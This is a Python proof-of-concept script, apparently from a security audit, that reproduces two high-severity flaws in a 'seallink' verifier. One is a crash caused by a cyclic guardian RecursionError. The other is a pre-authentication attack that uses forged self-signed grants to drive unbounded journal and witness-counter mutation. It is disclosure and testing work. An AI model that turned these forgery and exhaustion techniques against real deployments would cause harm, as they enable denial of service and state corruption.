#!/usr/bin/env python3
"""
PoC 08 (HIGH H-08 & H-09):
  - H-08: Unhandled `RecursionError` Crash on Self/Cyclic Guardian `origin_bundles_by_oid`
          (`seallink_verifier.py:5071, 6817`) + Origin-Certified Organization Authorities
          Permanently Broken (`5155, 5368, 5403, 6812, 6885, 7126` omit `origin_bundles_by_oid`).
  - H-09: Pre-Auth Unbounded `FencedJournal` Mutation & External CAS Witness Exhaustion in
          `verify_federation_disclosure` (`D19-FIX-07` / `SPEC-07 §3` violation,
          `seallink_verifier.py:15519-15527` vs issuer auth at `15566, 15603-15611`).

Exit 0 iff ALL exploits AND controls reproduce against unmodified draft.19 (fe8cc226).
"""
from __future__ import annotations

import copy
import sys
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT / "tools"))

import build_refusal_matrix as rm
import seallink_ref as sl
import seallink_verifier as sv

GENESIS_MAIN = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"


def _h32(label: str) -> str:
    return sl.sha256(label.encode("utf-8")).hex()


def attack_h08_cyclic_guardian_recursion_and_org_authority() -> None:
    fx = rm._build_base_origin_fixture()
    v = sv.Tier1Verifier(trusted_origin_issuer_pins=fx["trusted_origin_issuer_pins"], enforce_schemas=True, require_jsonschema=True)

    # --- 8A: Self-guardian cycle crashes verify_origin_and_status with unhandled RecursionError! ---
    ob_cyc = copy.deepcopy(fx["origin_bundle"])
    ch_cyc = copy.deepcopy(fx["chain"])
    oid = fx["_origin_id"]
    w_name = ob_cyc["name_binding"]["name"]
    w_pin = {"name": w_name, "owner_policy": ob_cyc["name_binding"]["owner_policy"], "registration": ob_cyc["name_binding"]["registration"]}

    # Replace guardian 1 with the ward itself (and re-sign 0x12 record + guardian assent)
    gr1 = ob_cyc["guardian_records"][0]
    gr1_p = copy.deepcopy(gr1["payload"])
    gr1_p["guardian"] = w_pin
    gr1_new = sl.sign_envelope(gr1_p, [fx["_keys"]["reg_cred"]["sk"]])
    gr1_old_ca = sl.content_addr(gr1)
    gr1_new_ca = sl.content_addr(gr1_new)
    ob_cyc["guardian_records"][0] = gr1_new
    # Update 0x12 anchor tx in ch_cyc
    for tx_v in ch_cyc["txs"].values():
        if isinstance(tx_v.get("opreturn_hex"), str) and gr1_old_ca in tx_v["opreturn_hex"]:
            tx_v["opreturn_hex"] = sl.encode_opreturn(0x12, gr1_new_ca).hex()
            tx_v.pop("outputs", None)
    # Build incoming guardian assent from the ward itself
    ga1_p = copy.deepcopy(ob_cyc["guardian_assents"][0]["payload"])
    ga1_p["party_name"] = w_name
    ga1_p["target_id"] = sl.object_id(gr1_p)
    ob_cyc["guardian_assents"][0] = sl.sign_envelope(ga1_p, [fx["_keys"]["ward_gr"]["sk"]])
    rm.normalize_chain_fixture(ch_cyc)

    hit_recursion = False
    try:
        v.verify_origin_and_status(ob_cyc, sv.ChainView(ch_cyc), origin_bundles_by_oid={oid: ob_cyc})
    except RecursionError:
        hit_recursion = True

    # --- 8B: Origin-certified organization authority permanently fails ORIGIN_UNVERIFIED ---
    # Make an autonomous organization origin (`id/org-ca`) certified by trusted root `id/reg-auth`,
    # then have `id/org-ca` issue a child origin `id/child-of-org` while trusting `id/org-ca`!
    fx_org = rm._build_base_origin_fixture()
    ch_org = copy.deepcopy(fx_org["chain"])
    ob_org = copy.deepcopy(fx_org["origin_bundle"])
    op_org = ob_org["origin"]["payload"]
    op_org["origin_class"] = "organization"
    op_org.pop("guardian_policy", None)
    op_org["claims"].pop("majority_commitment", None)
    ob_org.pop("guardian_records", None)
    ob_org.pop("guardian_assents", None)
    ob_org.pop("majority_disclosure", None)
    ob_org["origin"] = sl.sign_envelope(op_org, [fx_org["_keys"]["reg_cred"]["sk"]])
    org_oid = sl.object_id(op_org)
    ob_org["name_binding"]["origin_id"] = org_oid
    org_name = ob_org["name_binding"]["name"]
    org_pol = ob_org["name_binding"]["owner_policy"]
    org_reg = ob_org["name_binding"]["registration"]
    org_cred_kp = rm._kp("h08-org-cred")
    org_spk = bytes.fromhex(rm._spk_hex(org_pol))
    for tx_v in ch_org["txs"].values():
        if isinstance(tx_v.get("opreturn_hex"), str):
            if "534c4e4b09" in tx_v["opreturn_hex"]:
                tx_v["opreturn_hex"] = sl.encode_opreturn(0x09, sl.content_addr(ob_org["origin"])).hex()
                tx_v.pop("outputs", None)
            elif "534c4e4b0c" in tx_v["opreturn_hex"]:
                tx_v["opreturn_hex"] = sl.encode_opreturn(0x0C, sl.content_addr(ob_org["name_binding"])).hex()
                tx_v.pop("outputs", None)
    val_org = sl.jcs_encode({"link": {"cred": org_cred_kp["xonly"], "origin": org_oid}})
    for u_i in ch_org["names"][org_name]["updates"]:
        if u_i["op"] == "NAME_FIRSTUPDATE":
            u_i["output_script_hex"] = sl.encode_name_output("NAME_FIRSTUPDATE", org_spk, name=org_name.encode(), rand=b"\x11" * 20, value=val_org).hex()
        else:
            u_i["output_script_hex"] = sl.encode_name_output("NAME_UPDATE", org_spk, name=org_name.encode(), value=val_org).hex()
    rm.normalize_chain_fixture(ch_org)

    # Control: `ob_org` itself verifies cleanly as autonomous organization!
    v_root = sv.Tier1Verifier(trusted_origin_issuer_pins=fx_org["trusted_origin_issuer_pins"], enforce_schemas=True, require_jsonschema=True)
    st_org, err_org = v_root.verify_origin_and_status(ob_org, sv.ChainView(ch_org))
    assert err_org is None and st_org["capacity"] == "autonomous"

    # Now `org_name` (which carries `link.origin = org_oid`!) issues child origin `id/sub-user`!
    sub_kp = rm._kp("h08-sub-own")
    sub_pol = {"kind": "key", "pk": sub_kp["comp"]}
    sub_spk = bytes.fromhex(rm._spk_hex(sub_pol))
    sub_bind_seal_tx = _h32("h08-sub-bseal")
    sub_stat_seal_tx = _h32("h08-sub-sseal")
    sub_orig_tx = _h32("h08-sub-0x09")
    sub_reg_tx = _h32("h08-sub-reg")
    sub_0c_tx = _h32("h08-sub-0x0c")
    sub_bseal_pol = {"kind": "key", "pk": rm._kp("h08-sub-bs")["comp"]}
    sub_sseal_pol = {"kind": "key", "pk": rm._kp("h08-sub-ss")["comp"]}
    org_issuer_pin = {"name": org_name, "owner_policy": org_pol, "registration": org_reg, "role_policy": {"m": 1, "pks": [org_cred_kp["xonly"]]}}
    sub_op = {
        "binding_seal": {"script_policy": sub_bseal_pol, "txid": sub_bind_seal_tx, "vout": 0},
        "claims": {"intended_name": "id/sub-user", "intended_owner_policy": sub_pol},
        "genesis": GENESIS_MAIN, "issuer": org_issuer_pin,
        "name_recovery": {"mode": "none"}, "network": "main", "origin_class": "person",
        "request_sha256": _h32("h08-sub-req"),
        "status_seal": {"script_policy": sub_sseal_pol, "txid": sub_stat_seal_tx, "vout": 0},
        "subject_initial_key": rm._kp("h08-sub-init")["xonly"],
        "type": "seallink-origin/1",
    }
    sub_orig_env = sl.sign_envelope(sub_op, [org_cred_kp["sk"]])
    sub_oid = sl.object_id(sub_op)
    sub_nb = {
        "binding_mode": "initial", "genesis": GENESIS_MAIN, "name": "id/sub-user",
        "network": "main", "origin_id": sub_oid, "owner_policy": sub_pol,
        "registration": {"txid": sub_reg_tx, "vout": 0}, "seq": 1, "type": "seallink-name-binding/1",
    }
    ch_sub = copy.deepcopy(ch_org)
    ch_sub["txs"][sub_bind_seal_tx] = {"confirmed_height": 749000, "inputs": [rm.make_policy_input(_h32("h08-sf1"), 0, sub_bseal_pol)], "outputs": {"0": {"script_pubkey_hex": rm._spk_hex(sub_bseal_pol), "value_sat": 1000}}}
    ch_sub["txs"][sub_stat_seal_tx] = {"confirmed_height": 749000, "inputs": [rm.make_policy_input(_h32("h08-sf2"), 0, sub_sseal_pol)], "outputs": {"0": {"script_pubkey_hex": rm._spk_hex(sub_sseal_pol), "value_sat": 1000}}}
    ch_sub["txs"][sub_orig_tx] = {"confirmed_height": 749010, "inputs": [rm.make_policy_input(_h32("h08-sf3"), 0, sub_bseal_pol)], "opreturn_hex": sl.encode_opreturn(0x09, sl.content_addr(sub_orig_env)).hex(), "outputs": {}}
    ch_sub["txs"][sub_0c_tx] = {"confirmed_height": 749012, "inputs": [rm.make_policy_input(_h32("h08-sf4"), 0, sub_bseal_pol)], "opreturn_hex": sl.encode_opreturn(0x0C, sl.content_addr(sub_nb)).hex(), "outputs": {}}
    ch_sub["names"]["id/sub-user"] = {
        "registration": {"txid": sub_reg_tx, "vout": 0},
        "updates": [{
            "confirmed_height": 749011, "firstupdate_self_funded": True, "op": "NAME_FIRSTUPDATE",
            "output_script_hex": sl.encode_name_output("NAME_FIRSTUPDATE", sub_spk, name=b"id/sub-user", rand=b"\x55" * 20, value=sl.jcs_encode({"link": {"origin": sub_oid}})).hex(),
            "owner_policy": sub_pol, "txid": sub_reg_tx, "vout": 0,
        }],
    }
    ch_sub["txs"][sub_reg_tx] = {"confirmed_height": 749011, "outputs": {}}
    rm.normalize_chain_fixture(ch_sub)

    ob_sub = {"name_binding": sub_nb, "name_binding_txid": sub_0c_tx, "origin": sub_orig_env, "origin_anchor_txid": sub_orig_tx}
    v_both = sv.Tier1Verifier(
        trusted_origin_issuer_pins=list(fx_org["trusted_origin_issuer_pins"]) + [{"name": org_name, "owner_policy": org_pol, "registration": org_reg}],
        enforce_schemas=True, require_jsonschema=True,
    )
    # Even WITH `origin_bundles_by_oid={org_oid: ob_org}` supplied, verify_origin_and_status FAILS ORIGIN_UNVERIFIED!
    st_sub, err_sub = v_both.verify_origin_and_status(ob_sub, sv.ChainView(ch_sub), origin_bundles_by_oid={org_oid: ob_org})

    print("[H-08 - Cyclic Guardian RecursionError & Origin-Certified Org Authority Failure]")
    print(f"  8A Self-guardian cycle raised RecursionError: {hit_recursion}")
    print(f"  8B Control (org authority itself):            err={err_org}, capacity={st_org['capacity']}")
    print(f"  8B EXPLOIT (child issued by org authority):   st={st_sub}, err={err_sub} (even with origin_bundles_by_oid!)")

    assert hit_recursion is True
    assert st_sub is None and err_sub == "ORIGIN_UNVERIFIED"


def attack_h09_federation_disclosure_preauth_unbounded_journal_cas() -> None:
    """
    `verify_federation_disclosure:15523` calls `evaluate_seal(..., journal=journal, subject_id=gid)`
    80+ lines BEFORE verifying `grant`'s issuer signature (`15607`)!
    An unauthenticated caller holding ZERO holder/peer keys submits 3 forged self-signed grants
    referencing ANY spent P2WPKH UTXO and varying `capabilities[0].target` -> advances
    `journal.pos` AND `external_witness["pos"]` `0 -> 1 -> 2 -> 3` and writes 3 permanent closures!
    """
    v = sv.Tier1Verifier(enabled_modules=sv.Tier1Verifier._VALID_MODULES, enforce_schemas=True, require_jsonschema=True)
    fx = rm._base_invocation_fixture()
    ch = copy.deepcopy(fx["chain"])

    # Create 1 spent P2WPKH UTXO (can be ANY spent UTXO on chain!)
    sp_kp = rm._kp("h09-any-spent")
    sp_pol = {"kind": "key", "pk": sp_kp["comp"]}
    spent_tx = _h32("h09-spent-utxo")
    spender_tx = _h32("h09-spender-tx")
    ch["txs"][spent_tx] = {
        "confirmed_height": 749000,
        "inputs": [rm.make_policy_input(_h32("h09-src"), 0, sp_pol)],
        "outputs": {"0": {"script_pubkey_hex": rm._spk_hex(sp_pol), "spent_by_txid": spender_tx, "value_sat": 1000}},
    }
    ch["txs"][spender_tx] = {
        "confirmed_height": 749010,
        "inputs": [rm.make_policy_input(spent_tx, 0, sp_pol)],
        "outputs": {},
    }
    rm.normalize_chain_fixture(ch)
    chv = sv.ChainView(ch)

    alice_pin = {"name": "id/alice", "owner_policy": fx["_alice_owner_pol"], "registration": fx["_alice_reg"]}
    fed_pol = {
        "local_executor_name": fx["bundle"]["grants"][0]["payload"]["executor"],
        "require_contour_a": False,
        "trust_root_pin": alice_pin,
        "trusted_peers": ["id/peer-b"],
    }
    peer_ctx = {
        "issuance_txid": fx["invocation"]["payload"]["proof_path"][0]["issuance_txid"],
        "phase": "screening",
        "route_hops": [{"actor": "id/peer-b", "role": "counterparty"}],
    }

    ew: dict = {}
    j = sv.FencedJournal(_h32("h09-journal"), external_witness=ew, chain_scope=("main", GENESIS_MAIN))
    stranger_sk = rm._kp("h09-unauth-stranger")["sk"]

    # Negative control: forged grant with DIFFERENT issuer (not trust_root_pin) -> 0 journal writes!
    gp_ctrl = copy.deepcopy(fx["bundle"]["grants"][0]["payload"])
    gp_ctrl["issuer"]["name"] = "id/other"
    gp_ctrl["revocation"]["seal"] = {"script_policy": sp_pol, "txid": spent_tx, "vout": 0}
    r_ctrl = v.verify_federation_disclosure(fed_pol, peer_ctx, sl.sign_envelope(gp_ctrl, [stranger_sk]), chv, journal=j)
    assert r_ctrl.verdict == "REFUSE" and r_ctrl.refusal_code == "FEDERATION_POLICY_DENIED" and j.pos == 0 and ew["pos"] == 0

    # EXPLOIT: 3 forged self-signed grants naming public `trust_root_pin` as issuer -> 3 permanent closures & CAS +3!
    codes = []
    for i in range(3):
        gp_f = copy.deepcopy(fx["bundle"]["grants"][0]["payload"])
        gp_f["capabilities"][0]["target"] = f"folder:forged-{i}"
        gp_f["revocation"]["seal"] = {"script_policy": sp_pol, "txid": spent_tx, "vout": 0}
        forged_env = sl.sign_envelope(gp_f, [stranger_sk])  # COMPLETELY UNAUTHENTICATED!
        res = v.verify_federation_disclosure(fed_pol, peer_ctx, forged_env, chv, journal=j)
        codes.append(res.refusal_code)

    print("[H-09 - verify_federation_disclosure Pre-Auth Unbounded Journal & CAS Exhaustion]")
    print(f"  Control (wrong issuer):        {r_ctrl.refusal_code}, j.pos=0, ew.pos=0")
    print(f"  EXPLOIT (3 unauth grants):     codes={codes}, j.pos={j.pos}, ew.pos={ew['pos']}, closures={len(j.closures)}")

    assert codes == ["SEAL_SPENT", "SEAL_SPENT", "SEAL_SPENT"]
    assert j.pos == 3 and ew["pos"] == 3 and len(j.closures) == 3


if __name__ == "__main__":
    attack_h08_cyclic_guardian_recursion_and_org_authority()
    attack_h09_federation_disclosure_preauth_unbounded_journal_cas()
    print("POC_08_REPRODUCED_OK")
